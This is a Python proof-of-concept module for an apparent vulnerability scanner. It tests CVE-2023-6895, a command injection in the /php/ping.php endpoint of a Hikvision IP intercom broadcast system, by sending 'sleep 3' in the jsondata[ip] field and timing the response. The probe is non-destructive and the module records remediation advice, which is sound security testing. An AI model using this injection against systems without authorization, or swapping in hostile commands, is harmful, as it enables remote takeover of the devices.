"""海康威视 IP网络对讲广播系统 远程命令执行漏洞 POC (CVE-2023-6895)

漏洞说明:
    海康威视 IP网络对讲广播系统 3.0.3 的 /php/ping.php 接口存在命令注入漏洞，
    jsondata[ip] 参数未经过滤直接拼接进系统命令执行。

参考:
    - eeeeeeeeee-code/POC: wpoc/海康威视/海康威视CVE-2023-6895 IP网络对讲广播系统远程命令执行.md
    - CVE-2023-6895
"""

import asyncio
from modules.poc.base import BasePOC
from utils.logger import ScanResult


class HikvisionIntercomRCEPOC(BasePOC):
    tags = ["hikvision", "rce"]
    name = "海康威视 IP网络对讲广播系统 远程命令执行"
    severity = "critical"
    category = "远程代码执行"
    poc_id = "HikvisionIntercomRCE"
    cve = "CVE-2023-6895"

    # 无害验证：sleep 命令，Windows 和 Linux 兼容
    VERIFY_CMD = "sleep 3"
    VERIFY_TIMEOUT = 8

    async def check(self):
        url = self._build_url("/php/ping.php")

        # 数据格式：jsondata[type]=3&jsondata[ip]=<cmd>
        data = {
            "jsondata[type]": "3",
            "jsondata[ip]": self.VERIFY_CMD,
        }

        try:
            start = asyncio.get_event_loop().time()
            resp = await self.http.post(
                url,
                data=data,
                headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"},
                timeout=self.VERIFY_TIMEOUT,
            )
            elapsed = asyncio.get_event_loop().time() - start
        except Exception:
            return None

        if not resp or resp.get("status") != 200:
            return None

        text = resp.get("text", "")

        # 验证：耗时明显增长说明命令被执行
        # 同时检查响应不是标准的错误页面
        if elapsed > 2.0:
            # 排除常见错误页
            error_indicators = ["404 not found", "500 internal", "error page", "<title>error</title>"]
            if not any(ind in text.lower() for ind in error_indicators):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=self.severity,
                    target=url,
                    detail="海康威视 IP网络对讲广播系统 /php/ping.php 接口存在命令注入漏洞，"
                           "jsondata[ip] 参数未经过滤直接拼接执行系统命令。",
                    evidence=f"请求耗时 {elapsed:.1f}s（基线通常 <0.5s），响应长度 {len(text)} 字节",
                    solution="升级海康威视 IP网络对讲广播系统至安全版本；对 jsondata[ip] 参数进行严格过滤。",
                    cve=self.cve,
                    references=["https://github.com/eeeeeeeeee-code/POC"],
                ))
                return True

        return None